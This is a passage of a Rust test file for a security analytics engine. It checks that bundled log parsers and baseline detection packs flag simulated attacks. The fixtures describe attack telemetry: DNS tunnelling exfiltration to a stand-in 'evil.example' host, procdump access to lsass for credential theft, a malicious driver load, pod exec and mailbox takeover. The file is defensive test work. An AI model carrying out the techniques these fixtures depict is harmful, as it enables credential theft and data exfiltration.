// SPDX-License-Identifier: AGPL-3.0-or-later

//! Permanent CI parser-to-starter-pack & native-extractor contract tests (`v2.7.3-rc.4` + `rc.5`).
//!
//! Guarantees three invariants against the REAL bundled `deploy/parsers-ocsf/*/parser.yaml` VRL
//! parsers and REAL `deploy/baselines-pack/*.yaml` files:
//! 1. Every `default_enabled: true` bundled starter pack (all 12 enabled packs across the 17
//!    shipped packs) compiles in `nano-spool`, matches real VRL-parsed vendor telemetry, and
//!    emits at least one `custom.<slug>` deviation.
//! 2. Every native `v2.7.3-rc.4` extractor fix (OCSF `3007` User Management across Okta/M365/
//!    GitHub/Google Workspace, M365 trailing `.`, `201002` Registry Value `Set` + `reg_value.name`,
//!    `201004` Windows Service, K8s `create pods` privileged spec, Linux/macOS persistence paths
//!    + tightened `/startup/`, Zeek `4003` sensor-collapse guard, `1007` `ProcessAccess` skip,
//!    and `0.0.0.0`/loopback auth IP filter) works end-to-end on real parser output.
//! 3. Every `v2.7.3-rc.5` Enterprise Baselining Maturity capability (the 3 opt-in starter packs,
//!    ephemeral workload folding, cohort-scoped peer damping, circadian off-hours privileged
//!    detection, machine-cadence automation burst, and cross-event sequence bi-grams) works
//!    end-to-end on real VRL-parsed vendor telemetry.

use arc_swap::ArcSwap;
use chrono::{TimeZone, Utc};
use nano_budget::RuntimeResourceBudget;
use nano_spool::ingest::{ParserRegistry, DEFAULT_PARSERS_DIR};
use nano_spool::storage::behavior_definitions::{
    CompiledBaselineDefinitions, CustomBaselineDefinitionWire, CustomBaselineMode,
    CustomBaselineSpecWire, SpoolBaselineDefinitionsPayload, TenantBaselineDefinitionsPayload,
};
use nano_spool::storage::behavior_ledger::{
    build_behavior_delta_from_records, build_behavior_delta_from_records_with_defs,
    deterministic_source_type_id, BehaviorLedgerConfig, BehaviorLedgerReducer, BehaviorRelation,
};
use nano_spool::types::{OcsfRecord, MS_PER_DAY};
use serde::Deserialize;
use serde_json::json;
use std::collections::{BTreeMap, BTreeSet};
use std::path::PathBuf;
use std::sync::{Arc, OnceLock};

fn shared_registry() -> &'static Arc<ParserRegistry> {
    static REG: OnceLock<Arc<ParserRegistry>> = OnceLock::new();
    REG.get_or_init(|| {
        let (reg, report) = ParserRegistry::load_from_dir(DEFAULT_PARSERS_DIR)
            .expect("load all bundled OCSF parsers");
        assert!(
            report.failures.is_empty(),
            "bundled OCSF parsers failed to compile: {:?}",
            report.failures
        );
        Arc::new(reg)
    })
}

#[derive(Debug, Deserialize)]
struct SingleParserYaml {
    name: String,
    ocsf_version: String,
    #[serde(default)]
    match_values: Vec<String>,
    parser_vrl: String,
}

/// Production-realistic single-sibling registry for `windows_event_xml_ocsf`, which shares
/// `match_values: [windows_event]` with `windows_event_ocsf` (per parser docs: deploy one
/// wire-format sibling per `source_type`) so callers route with real `source_type = "windows_event"`
/// and receive `rec.source_type == "windows_event"` without any synthetic override.
fn windows_event_xml_registry() -> &'static Arc<ParserRegistry> {
    static XML_REG: OnceLock<Arc<ParserRegistry>> = OnceLock::new();
    XML_REG.get_or_init(|| {
        let path = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("deploy")
            .join("parsers-ocsf")
            .join("windows_event_xml")
            .join("parser.yaml");
        let body = std::fs::read_to_string(&path)
            .unwrap_or_else(|e| panic!("failed to read {}: {e}", path.display()));
        let parsed: SingleParserYaml = serde_yaml::from_str(&body)
            .unwrap_or_else(|e| panic!("failed to parse {}: {e}", path.display()));
        let reg = ParserRegistry::new();
        reg.hot_swap_parser_with_options(
            &parsed.name,
            &parsed.parser_vrl,
            &parsed.ocsf_version,
            &parsed.match_values,
            None,
        )
        .unwrap_or_else(|e| panic!("failed to compile windows_event_xml_ocsf: {e}"));
        Arc::new(reg)
    })
}

fn parse_vendor_event(
    parser_hint: &str,
    expected_source_type: &str,
    raw: &str,
    ts_ms: i64,
    seq: u64,
) -> OcsfRecord {
    // Route through the REAL parser registry without overwriting `rec.source_type`!
    // For `windows_event_xml_ocsf` (XML sibling sharing `match_values: [windows_event]`), route
    // with `Some(expected_source_type)` through the dedicated single-sibling registry so real
    // `match_values` routing is verified end-to-end. For `windows_event_ocsf` / `windows_sysmon_ocsf`
    // in the multi-sibling `shared_registry()`, use `parser_hint` to disambiguate JSON vs XML
    // siblings; otherwise pass `expected_source_type` directly.
    let mut rec = if parser_hint == "windows_event_xml_ocsf" {
        // Ensure full bundled suite ALSO compiled `windows_event_xml_ocsf` cleanly via `shared_registry()`.
        let _ = shared_registry();
        windows_event_xml_registry().parse_raw(
            Some(expected_source_type),
            raw,
            ts_ms,
            (seq & 0xFFFF) as u16,
        )
    } else {
        let route_hint = if matches!(
            parser_hint,
            "windows_event_ocsf"
                | "windows_event_text_ocsf"
                | "windows_sysmon_ocsf"
                | "sysmon_xml_ocsf"
        ) {
            parser_hint
        } else {
            expected_source_type
        };
        shared_registry().parse_raw(Some(route_hint), raw, ts_ms, (seq & 0xFFFF) as u16)
    };
    assert_eq!(
        rec.source_type, expected_source_type,
        "parser {parser_hint} resolved unexpected source_type {:?} (expected {expected_source_type:?})",
        rec.source_type
    );
    // Align event & ingest timestamps cleanly to the simulated day so skew checks reflect live flow.
    rec.event_time_ms = ts_ms;
    rec.ingest_time_ms = ts_ms + 500;
    if let Some(obj) = rec.payload.as_object_mut() {
        obj.insert("time".to_string(), json!(ts_ms));
    }
    rec
}

#[derive(Debug, Deserialize)]
struct StarterPackYaml {
    slug: String,
    name: String,
    family: String,
    mode: CustomBaselineMode,
    #[serde(default)]
    privileged: bool,
    #[serde(default = "default_true")]
    default_enabled: bool,
    #[serde(default)]
    default_shadow: bool,
    spec: CustomBaselineSpecWire,
}

fn default_true() -> bool {
    true
}

fn load_bundled_starter_packs() -> BTreeMap<String, StarterPackYaml> {
    let pack_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("deploy")
        .join("baselines-pack");
    let mut out = BTreeMap::new();
    for entry in std::fs::read_dir(&pack_dir)
        .unwrap_or_else(|e| panic!("failed to read {}: {e}", pack_dir.display()))
    {
        let path = entry.unwrap().path();
        if path.extension().and_then(|s| s.to_str()) != Some("yaml") {
            continue;
        }
        let body = std::fs::read_to_string(&path)
            .unwrap_or_else(|e| panic!("failed to read {}: {e}", path.display()));
        let parsed: StarterPackYaml = serde_yaml::from_str(&body)
            .unwrap_or_else(|e| panic!("failed to parse {}: {e}", path.display()));
        out.insert(parsed.slug.clone(), parsed);
    }
    out
}

#[test]
fn every_enabled_bundled_starter_pack_matches_real_parser_output_and_emits_deviation() {
    let packs = load_bundled_starter_packs();
    assert_eq!(
        packs.len(),
        17,
        "expected 17 bundled starter packs in deploy/baselines-pack/"
    );

    let enabled_slugs: BTreeSet<String> = packs
        .values()
        .filter(|p| p.default_enabled)
        .map(|p| p.slug.clone())
        .collect();
    assert_eq!(
        enabled_slugs.len(),
        12,
        "expected 12 default-enabled starter packs, got {enabled_slugs:?}"
    );

    let defs_wire: Vec<CustomBaselineDefinitionWire> = packs
        .values()
        .filter(|p| p.default_enabled)
        .map(|p| CustomBaselineDefinitionWire {
            slug: p.slug.clone(),
            version: 1,
            name: p.name.clone(),
            family: p.family.clone(),
            mode: p.mode,
            privileged: p.privileged,
            enabled: true,
            shadow: p.default_shadow,
            spec: p.spec.clone(),
        })
        .collect();

    let payload = SpoolBaselineDefinitionsPayload {
        revision: 1,
        tenants: vec![TenantBaselineDefinitionsPayload {
            tenant_id: "t1".to_string(),
            builtin_overrides: Vec::new(),
            tier0_subjects: Vec::new(),
            definitions: defs_wire,
        }],
    };
    let (compiled, report) =
        CompiledBaselineDefinitions::compile(payload).expect("all enabled starter packs compile");
    assert!(
        report.rejected_definitions.is_empty(),
        "rejected starter packs: {:?}",
        report.rejected_definitions
    );
    let compiled = Arc::new(compiled);

    let budget = RuntimeResourceBudget::for_testing(4 * nano_budget::GIB, 4).behavior_ledger_budget();
    let mut reducer = BehaviorLedgerReducer::new(BehaviorLedgerConfig {
        budget,
        ..Default::default()
    })
    .with_baseline_definitions(Arc::new(ArcSwap::from(Arc::clone(&compiled))));

    let base_ts = Utc
        .with_ymd_and_hms(2026, 8, 18, 12, 0, 0)
        .unwrap()
        .timestamp_millis();
    let mut seq = 1u64;

    // Warm Days 0..=2 for the 3 non-privileged volume/rate_burst packs (s3, dns_txt, saas_file).
    for d in 0..3i64 {
        let ts = base_ts + d * MS_PER_DAY;
        let mut warm = Vec::new();
        // 1. S3 normal daily download (10 KB/day) via real `aws_s3_access` parser.
        let s3_warm = r#"79a59df900b949e55d96a1e698fbacedfd6e09d98eacf8f8d5218e7cd47ef2be prod-data [18/Aug/2026:12:00:00 +0000] 192.0.2.3 arn:aws:iam::123456789012:user/alice 3E57427F3EXAMPLE REST.GET.OBJECT reports/daily.csv "GET /reports/daily.csv HTTP/1.1" 200 - 10000 10000 12 10 "-" "aws-cli/2.15" -"#;
        warm.push(parse_vendor_event(
            "aws_s3_access_ocsf",
            "aws_s3_access",
            s3_warm,
            ts + 100,
            seq,
        ));
        seq += 1;

        // 2. Zeek DNS TXT baseline (2 TXT queries/day from internal host 10.20.30.40 via sensor zeek-sensor-01).
        for q in 0..2 {
            let dns_raw = json!({
                "_path": "dns",
                "ts": (ts / 1000) as f64 + q as f64,
                "uid": format!("CdnsWarm{d}_{q}"),
                "node": "zeek-sensor-01",
                "id.orig_h": "10.20.30.40",
                "id.orig_p": 51000 + q,
                "id.resp_h": "10.0.0.53",
                "id.resp_p": 53,
                "proto": "udp",
                "query": format!("spf{q}.c2.evil.example"),
                "qtype_name": "TXT",
                "rcode_name": "NOERROR"
            })
            .to_string();
            warm.push(parse_vendor_event(
                "zeek_ocsf",
                "zeek_dns",
                &dns_raw,
                ts + 200 + q * 1000,
                seq,
            ));
            seq += 1;
        }

        // 3. SaaS file download baseline (2 downloads/day on both M365 SharePoint & GWS Drive).
        for f in 0..2 {
            let m365_dl = json!({
                "CreationTime": "2026-08-18T12:00:00",
                "Id": format!("m365-dl-warm-{d}-{f}"),
                "Operation": "FileDownloaded",
                "OrganizationId": "org-1",
                "ResultStatus": "Succeeded",
                "Workload": "SharePoint",
                "ClientIP": "203.0.113.55",
                "ObjectId": format!("https://example.sharepoint.com/sites/eng/doc_{f}.docx"),
                "UserId": "jane.doe@example.com",
                "SourceFileName": format!("doc_{f}.docx")
            })
            .to_string();
            warm.push(parse_vendor_event(
                "microsoft_365_ocsf",
                "microsoft_365",
                &m365_dl,
                ts + 300 + f * 1000,
                seq,
            ));
            seq += 1;

            let gws_dl = json!({
                "kind": "admin#reports#activity",
                "id": { "time": "2026-08-18T12:00:00Z", "uniqueQualifier": format!("{d}{f}99"), "applicationName": "drive", "customerId": "C01" },
                "actor": { "email": "bob.drive@example.com", "profileId": "1145" },
                "ipAddress": "203.0.113.56",
                "events": [{
                    "type": "access",
                    "name": "download",
                    "parameters": [
                        { "name": "doc_id", "value": format!("doc-gws-{d}-{f}") },
                        { "name": "doc_title", "value": format!("Spec {f}") }
                    ]
                }]
            })
            .to_string();
            warm.push(parse_vendor_event(
                "google_workspace_ocsf",
                "gws_drive",
                &gws_dl,
                ts + 400 + f * 1000,
                seq,
            ));
            seq += 1;
        }

        // 4. AD workstation lateral logon baseline (alice.lat LogonType 3 to ws-home-01.corp.local
        //    via real `windows_event_ocsf` JSON parser which emits `logon_type_id: 3`).
        let ad_warm = json!({
            "event_id": 4624,
            "computer": "ws-home-01.corp.local",
            "timestamp": "2026-08-18T12:00:00Z",
            "event_data": {
                "TargetUserName": "alice.lat",
                "TargetDomainName": "CORP",
                "LogonType": 3,
                "IpAddress": "10.10.1.50",
                "WorkstationName": "WS-SRC-01"
            }
        })
        .to_string();
        warm.push(parse_vendor_event(
            "windows_event_ocsf",
            "windows_event",
            &ad_warm,
            ts + 500,
            seq,
        ));
        seq += 1;

        // 5. Proofpoint outbound email baseline (2 distinct external recipients/day).
        let email_warm = json!({
            "type": "message",
            "ts": "2026-08-18T12:00:00Z",
            "filter": { "routeDirection": "outbound", "disposition": "continue" },
            "envelope": {
                "from": "sender.email@corp.example",
                "rcpts": ["partner1@vendor.example", "partner2@vendor.example"]
            }
        })
        .to_string();
        warm.push(parse_vendor_event(
            "proofpoint_ocsf",
            "proofpoint",
            &email_warm,
            ts + 600,
            seq,
        ));
        seq += 1;

        // 6. Sysmon EID 7 habitual kernel driver baseline (`ntfs.sys` on `ws-drv-01`).
        let mod_warm = json!({
            "event_id": 7,
            "computer": "ws-drv-01",
            "timestamp": "2026-08-18T12:00:00Z",
            "event_data": {
                "UtcTime": "2026-08-18 12:00:00.000",
                "Image": "C:\\Windows\\System32\\svchost.exe",
                "ImageLoaded": "C:\\Windows\\System32\\drivers\\ntfs.sys",
                "Signed": "true",
                "Signature": "Microsoft Windows",
                "SignatureStatus": "Valid"
            }
        })
        .to_string();
        warm.push(parse_vendor_event(
            "windows_sysmon_ocsf",
            "windows_sysmon",
            &mod_warm,
            ts + 700,
            seq,
        ));
        seq += 1;

        let delta = build_behavior_delta_from_records_with_defs(
            &format!("pack-warm-d{d}"),
            "t1",
            &warm,
            budget,
            0,
            true,
            Some(Arc::clone(&compiled)),
        );
        let _ = reducer.fold_delta(&delta);
    }

    // Live Day 3: trigger EVERY ONE of the 8 default-enabled starter packs through real VRL parsers!
    let live_ts = base_ts + 3 * MS_PER_DAY;
    let mut live_recs = Vec::new();

    // Pack 1: `k8s_pod_exec_egress` (Day-0 privileged — zero warm-up needed!)
    let k8s_exec_raw = r#"{"kind":"Event","apiVersion":"audit.k8s.io/v1","level":"Request","auditID":"k8s-exec-1","stage":"ResponseStarted","requestURI":"/api/v1/namespaces/prod/pods/payments-api-0/exec?command=sh","verb":"create","user":{"username":"attacker@example.com"},"sourceIPs":["10.0.0.9"],"userAgent":"kubectl/v1.29.0","objectRef":{"resource":"pods","namespace":"prod","name":"payments-api-0","subresource":"exec","apiVersion":"v1"},"responseStatus":{"metadata":{},"code":101},"requestReceivedTimestamp":"2026-08-21T12:00:00.000000Z"}"#;
    live_recs.push(parse_vendor_event(
        "kubernetes_audit_ocsf",
        "kubernetes_audit",
        k8s_exec_raw,
        live_ts + 100,
        seq,
    ));
    seq += 1;

    // Pack 2: `ci_github_secret_access` (Day-0 privileged!)
    let gh_secret_raw = r#"{"@timestamp":1787313600000,"_document_id":"gh-sec-1","action":"repo.actions_secret_update","actor":"rogue-ci","actor_id":9911,"actor_ip":"198.51.100.88","org":"example-org","repo":"example-org/prod-payments","repository":"example-org/prod-payments","operation_type":"modify"}"#;
    live_recs.push(parse_vendor_event(
        "github_audit_ocsf",
        "github_audit",
        gh_secret_raw,
        live_ts + 200,
        seq,
    ));
    seq += 1;

    // Pack 3: `idp_breakglass_admin_login` (Day-0 privileged!)
    let okta_bg_raw = r#"{"uuid":"bg-1","published":"2026-08-21T12:01:00.000Z","eventType":"user.session.start","severity":"INFO","actor":{"id":"00ubg1","type":"User","alternateId":"breakglass-admin@example.com","displayName":"Breakglass Admin"},"client":{"ipAddress":"198.51.100.77"},"outcome":{"result":"SUCCESS"},"authenticationContext":{"credentialType":"PASSWORD"},"target":[]}"#;
    live_recs.push(parse_vendor_event(
        "okta_ocsf",
        "okta",
        okta_bg_raw,
        live_ts + 300,
        seq,
    ));
    seq += 1;

    // Pack 4: `saas_oauth_app_consent_rare` (Day-0 privileged — test M365 trailing dot + Okta + GWS token!)
    let m365_oauth_raw = r#"{"CreationTime":"2026-08-21T12:02:00","Id":"m365-oauth-1","Operation":"Consent to application.","OrganizationId":"org-1","ResultStatus":"Succeeded","Workload":"AzureActiveDirectory","ClientIP":"198.51.100.40","ObjectId":"EvilMailSyncApp","UserId":"victim.m365@example.com","Target":[{"ID":"EvilMailSyncApp","Type":1}]}"#;
    live_recs.push(parse_vendor_event(
        "microsoft_365_ocsf",
        "microsoft_365",
        m365_oauth_raw,
        live_ts + 400,
        seq,
    ));
    seq += 1;

    let okta_oauth_raw = r#"{"uuid":"okta-oauth-1","published":"2026-08-21T12:02:10.000Z","eventType":"app.oauth2.as.consent.grant","severity":"INFO","actor":{"id":"00u2","type":"User","alternateId":"victim.okta@example.com"},"client":{"ipAddress":"198.51.100.41"},"outcome":{"result":"SUCCESS"},"target":[{"id":"0oa9","type":"AppInstance","displayName":"RogueOAuthCollector"}]}"#;
    live_recs.push(parse_vendor_event(
        "okta_ocsf",
        "okta_system_log",
        okta_oauth_raw,
        live_ts + 410,
        seq,
    ));
    seq += 1;

    let gws_oauth_raw = r#"{"kind":"admin#reports#activity","id":{"time":"2026-08-21T12:02:20Z","uniqueQualifier":"-823456","applicationName":"token","customerId":"C01"},"actor":{"email":"victim.gws@example.com","profileId":"1145","applicationInfo":{"applicationName":"Third Party Backup Tool","oauthClientId":"12345.apps.googleusercontent.com"}},"ipAddress":"198.51.100.42","events":[{"type":"auth","name":"authorize","parameters":[{"name":"app_name","value":"Third Party Backup Tool"}]}]}"#;
    live_recs.push(parse_vendor_event(
        "google_workspace_ocsf",
        "gws_token",
        gws_oauth_raw,
        live_ts + 420,
        seq,
    ));
    seq += 1;

    // Pack 5: `m365_mailbox_takeover` (Day-0 privileged!)
    let m365_bec_raw = r#"{"CreationTime":"2026-08-21T12:03:00","Id":"m365-bec-1","Operation":"New-InboxRule","OrganizationId":"org-1","ResultStatus":"Succeeded","Workload":"Exchange","ClientIP":"198.51.100.90","ObjectId":"example.com/Users/CFO","UserId":"cfo@example.com","MailboxOwnerUPN":"cfo@example.com"}"#;
    live_recs.push(parse_vendor_event(
        "microsoft_365_ocsf",
        "microsoft_365",
        m365_bec_raw,
        live_ts + 500,
        seq,
    ));
    seq += 1;

    // Pack 6: `s3_cross_account_exfil` (5 MB burst vs 10 KB daily baseline!)
    let s3_exfil_raw = r#"79a59df900b949e55d96a1e698fbacedfd6e09d98eacf8f8d5218e7cd47ef2be prod-data [21/Aug/2026:12:04:00 +0000] 198.51.100.91 arn:aws:iam::123456789012:user/alice 999EXFIL1EXAMPLE REST.GET.OBJECT dumps/customers_full.parquet "GET /dumps/customers_full.parquet HTTP/1.1" 200 - 5000000 5000000 45 40 "-" "curl/8.0" -"#;
    live_recs.push(parse_vendor_event(
        "aws_s3_access_ocsf",
        "aws_s3_access",
        s3_exfil_raw,
        live_ts + 600,
        seq,
    ));
    seq += 1;

    // Pack 7: `dns_txt_null_tunneling` (30 TXT queries in 1 hour from 10.20.30.40 via zeek-sensor-01!)
    for q in 0..30 {
        let dns_raw = json!({
            "_path": "dns",
            "ts": (live_ts / 1000) as f64 + q as f64,
            "uid": format!("CdnsExfil{q}"),
            "node": "zeek-sensor-01",
            "id.orig_h": "10.20.30.40",
            "id.orig_p": 52000 + q,
            "id.resp_h": "10.0.0.53",
            "id.resp_p": 53,
            "proto": "udp",
            "query": format!("chunk{q:03}.exfil.c2.evil.example"),
            "qtype_name": "TXT",
            "rcode_name": "NOERROR"
        })
        .to_string();
        live_recs.push(parse_vendor_event(
            "zeek_ocsf",
            "zeek_dns",
            &dns_raw,
            live_ts + 1_000 + q * 500,
            seq,
        ));
        seq += 1;
    }

    // Pack 8: `saas_file_exfil_burst` (30 SharePoint downloads/shares + 30 GWS Drive downloads/shares in 1h!)
    for f in 0..30 {
        let op = if f % 5 == 0 {
            "AnonymousLinkCreated"
        } else {
            "FileDownloaded"
        };
        let m365_exfil = json!({
            "CreationTime": "2026-08-21T12:05:00",
            "Id": format!("m365-exfil-{f}"),
            "Operation": op,
            "OrganizationId": "org-1",
            "ResultStatus": "Succeeded",
            "Workload": "SharePoint",
            "ClientIP": "198.51.100.92",
            "ObjectId": format!("https://example.sharepoint.com/sites/finance/secret_{f}.xlsx"),
            "UserId": "jane.doe@example.com",
            "SourceFileName": format!("secret_{f}.xlsx")
        })
        .to_string();
        live_recs.push(parse_vendor_event(
            "microsoft_365_ocsf",
            "microsoft_365",
            &m365_exfil,
            live_ts + 20_000 + f * 500,
            seq,
        ));
        seq += 1;

        let gws_ev = if f % 5 == 0 {
            "change_user_access"
        } else {
            "download"
        };
        let gws_exfil = json!({
            "kind": "admin#reports#activity",
            "id": { "time": "2026-08-21T12:05:00Z", "uniqueQualifier": format!("99{f:04}"), "applicationName": "drive", "customerId": "C01" },
            "actor": { "email": "bob.drive@example.com", "profileId": "1145" },
            "ipAddress": "198.51.100.93",
            "events": [{
                "type": "access",
                "name": gws_ev,
                "parameters": [
                    { "name": "doc_id", "value": format!("secret-gws-{f}") },
                    { "name": "doc_title", "value": format!("Customer DB {f}") }
                ]
            }]
        })
        .to_string();
        live_recs.push(parse_vendor_event(
            "google_workspace_ocsf",
            "gws_drive",
            &gws_exfil,
            live_ts + 40_000 + f * 500,
            seq,
        ));
        seq += 1;
    }

    // Pack 9: `ad_workstation_lateral_logon` (alice.lat RDP LogonType 10 to novel srv-fin-09.corp.local!)
    let ad_lat_raw = json!({
        "event_id": 4624,
        "computer": "srv-fin-09.corp.local",
        "timestamp": "2026-08-21T12:10:00Z",
        "event_data": {
            "TargetUserName": "alice.lat",
            "TargetDomainName": "CORP",
            "LogonType": 10,
            "IpAddress": "10.10.1.50",
            "WorkstationName": "WS-SRC-01"
        }
    })
    .to_string();
    live_recs.push(parse_vendor_event(
        "windows_event_ocsf",
        "windows_event",
        &ad_lat_raw,
        live_ts + 60_000,
        seq,
    ));
    seq += 1;

    // Pack 10: `email_outbound_recipient_burst` (multi-recipient Proofpoint array fan-out -> 12 distinct recipients!)
    let burst_rcpts: Vec<String> = (0..12).map(|i| format!("target{i}@external.example")).collect();
    let email_burst_raw = json!({
        "type": "message",
        "ts": "2026-08-21T12:11:00Z",
        "filter": { "routeDirection": "outbound", "disposition": "continue" },
        "envelope": {
            "from": "sender.email@corp.example",
            "rcpts": burst_rcpts
        }
    })
    .to_string();
    live_recs.push(parse_vendor_event(
        "proofpoint_ocsf",
        "proofpoint",
        &email_burst_raw,
        live_ts + 61_000,
        seq,
    ));
    seq += 1;

    // Pack 11: `edr_lsass_process_access_actor` (Day-0 privileged, non-shadow: procdump.exe -> lsass.exe!)
    let lsass_raw = json!({
        "event_id": 10,
        "computer": "ws-lsass-01",
        "timestamp": "2026-08-21T12:12:00Z",
        "event_data": {
            "UtcTime": "2026-08-21 12:12:00.000",
            "SourceImage": "C:\\Tools\\procdump.exe",
            "TargetImage": "C:\\Windows\\System32\\lsass.exe",
            "SourceProcessId": 4444,
            "TargetProcessId": 600,
            "GrantedAccess": "0x1010"
        }
    })
    .to_string();
    live_recs.push(parse_vendor_event(
        "windows_sysmon_ocsf",
        "windows_sysmon",
        &lsass_raw,
        live_ts + 62_000,
        seq,
    ));
    seq += 1;

    // Pack 12: `endpoint_driver_module_load_rare` (novel temp BYOVD `.sys` driver load fires,
    // while routine user-mode `.dll` load is filtered out so it never exhausts per-host cap!).
    let user_dll_raw = json!({
        "event_id": 7,
        "computer": "ws-drv-01",
        "timestamp": "2026-08-21T12:12:30Z",
        "event_data": {
            "UtcTime": "2026-08-21 12:12:30.000",
            "Image": "C:\\Windows\\System32\\rundll32.exe",
            "ImageLoaded": "C:\\Users\\Public\\benign_userlib.dll",
            "Signed": "false",
            "SignatureStatus": "Untrusted"
        }
    })
    .to_string();
    live_recs.push(parse_vendor_event(
        "windows_sysmon_ocsf",
        "windows_sysmon",
        &user_dll_raw,
        live_ts + 62_500,
        seq,
    ));
    seq += 1;

    let byovd_raw = json!({
        "event_id": 7,
        "computer": "ws-drv-01",
        "timestamp": "2026-08-21T12:13:00Z",
        "event_data": {
            "UtcTime": "2026-08-21 12:13:00.000",
            "Image": "C:\\Windows\\System32\\rundll32.exe",
            "ImageLoaded": "C:\\Windows\\Temp\\byovd_9a8b7c6d.sys",
            "Signed": "false",
            "SignatureStatus": "Untrusted"
        }
    })
    .to_string();
    live_recs.push(parse_vendor_event(
        "windows_sysmon_ocsf",
        "windows_sysmon",
        &byovd_raw,
        live_ts + 63_000,
        seq,
    ));

    let live_delta = build_behavior_delta_from_records_with_defs(
        "pack-live-d3",
        "t1",
        &live_recs,
        budget,
        0,
        false,
        Some(Arc::clone(&compiled)),
    );
    let devs = reducer.fold_delta(&live_delta);

    let emitted_slugs: BTreeSet<String> = devs
        .iter()
        .filter_map(|d| d.definition_id.clone())
        .collect();
    assert_eq!(
        emitted_slugs, enabled_slugs,
        "EVERY default-enabled starter pack must match real parser output and emit a deviation! missing={:?}",
        enabled_slugs.difference(&emitted_slugs).collect::<Vec<_>>()
    );

    // Spot-check exact subjects/objects to guarantee zero sensor-collapse & accurate field extraction!
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("k8s_pod_exec_egress")
            && d.subject == "attacker@example.com"
            && d.object == "prod/payments-api-0"
            && !d.shadow),
        "k8s_pod_exec_egress must emit prod/payments-api-0 non-shadow"
    );
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("dns_txt_null_tunneling")
            && d.subject == "10.20.30.40"
            && d.object == "evil.example"),
        "dns_txt_null_tunneling must attribute to client IP 10.20.30.40, NOT zeek-sensor-01"
    );
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("m365_mailbox_takeover")
            && d.subject == "cfo@example.com"
            && d.object == "new-inboxrule:cfo@example.com"
            && !d.shadow),
        "m365_mailbox_takeover must emit new-inboxrule:cfo@example.com non-shadow"
    );
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("idp_breakglass_admin_login")
            && d.subject == "breakglass-admin@example.com"
            && d.object == "198.51.100.77"
            && !d.shadow),
        "idp_breakglass_admin_login must fire on Day-0 first breakglass login!"
    );
    assert_eq!(
        devs.iter()
            .filter(|d| d.definition_id.as_deref() == Some("saas_oauth_app_consent_rare"))
            .count(),
        3,
        "saas_oauth_app_consent_rare must fire across M365, Okta, AND Google Workspace!"
    );
    assert_eq!(
        devs.iter()
            .filter(|d| d.definition_id.as_deref() == Some("saas_file_exfil_burst"))
            .count(),
        2,
        "saas_file_exfil_burst must fire across BOTH M365 SharePoint AND Google Drive!"
    );
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("ad_workstation_lateral_logon")
            && d.subject == "alice.lat"
            && d.object == "srv-fin-09.corp.local"),
        "ad_workstation_lateral_logon must emit alice.lat -> srv-fin-09.corp.local"
    );
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("email_outbound_recipient_burst")
            && d.subject == "sender.email@corp.example"),
        "email_outbound_recipient_burst must fan out Proofpoint email.to[] array and fire!"
    );
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("edr_lsass_process_access_actor")
            && d.subject == "ws-lsass-01"
            && d.object == "c:/tools/procdump.exe"
            && d.shadow),
        "edr_lsass_process_access_actor must fire in default shadow mode with normalized full actor path c:/tools/procdump.exe; got={:?}",
        devs.iter()
            .filter(|d| d.definition_id.as_deref() == Some("edr_lsass_process_access_actor"))
            .collect::<Vec<_>>()
    );
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("endpoint_driver_module_load_rare")
            && d.subject == "ws-drv-01"
            && d.object == "c:/windows/temp/<tmp>.sys"),
        "endpoint_driver_module_load_rare must normalize BYOVD temp path via file_path normalizer; got={:?}",
        devs.iter().filter(|d| d.definition_id.as_deref() == Some("endpoint_driver_module_load_rare")).collect::<Vec<_>>()
    );
    assert!(
        !devs.iter().any(|d| d.definition_id.as_deref() == Some("endpoint_driver_module_load_rare")
            && d.object.contains("benign_userlib.dll")),
        "endpoint_driver_module_load_rare must filter out routine user-mode .dll loads!"
    );
}

#[test]
fn native_v273_rc4_extractors_fire_through_real_bundled_ocsf_parsers() {
    let budget = RuntimeResourceBudget::for_testing(4 * nano_budget::GIB, 4).behavior_ledger_budget();
    let mut reducer = BehaviorLedgerReducer::new(BehaviorLedgerConfig {
        budget,
        ..Default::default()
    });
    let base_ts = Utc
        .with_ymd_and_hms(2026, 8, 18, 12, 0, 0)
        .unwrap()
        .timestamp_millis();
    let mut seq = 1u64;

    // Warm Days 0..=2: establish baseline OneDrive Run registry value (201002 Set!) and normal
    // processes on `ws-01`, plus establish normal `10.10.20.30` DNS A traffic via Zeek sensor.
    for d in 0..3i64 {
        let ts = base_ts + d * MS_PER_DAY;
        let mut warm = Vec::new();
        let sysmon_reg_warm = json!({
            "event_id": 13,
            "computer": "ws-01",
            "timestamp": "2026-08-18T12:00:00Z",
            "event_data": {
                "UtcTime": "2026-08-18 12:00:00.000",
                "User": "CORP\\alice",
                "Image": "C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe",
                "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive",
                "Details": "C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe /background"
            }
        })
        .to_string();
        warm.push(parse_vendor_event(
            "windows_sysmon_ocsf",
            "windows_sysmon",
            &sysmon_reg_warm,
            ts + 100,
            seq,
        ));
        seq += 1;

        let win_svc_warm = r#"<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Service Control Manager"/><EventID>7045</EventID><Level>4</Level><TimeCreated SystemTime="2026-08-18T12:00:00.000Z"/><EventRecordID>10</EventRecordID><Channel>System</Channel><Computer>ws-01</Computer></System><EventData><Data Name="ServiceName">CorpAgentSvc</Data><Data Name="ImagePath">C:\Program Files\Corp\agent.exe</Data><Data Name="AccountName">LocalSystem</Data></EventData></Event>"#;
        warm.push(parse_vendor_event(
            "windows_event_xml_ocsf",
            "windows_event",
            win_svc_warm,
            ts + 150,
            seq,
        ));
        seq += 1;

        let zeek_dns_a = json!({
            "_path": "dns",
            "ts": (ts / 1000) as f64,
            "uid": format!("CnormA{d}"),
            "node": "zeek-sensor-01",
            "id.orig_h": "10.10.20.30",
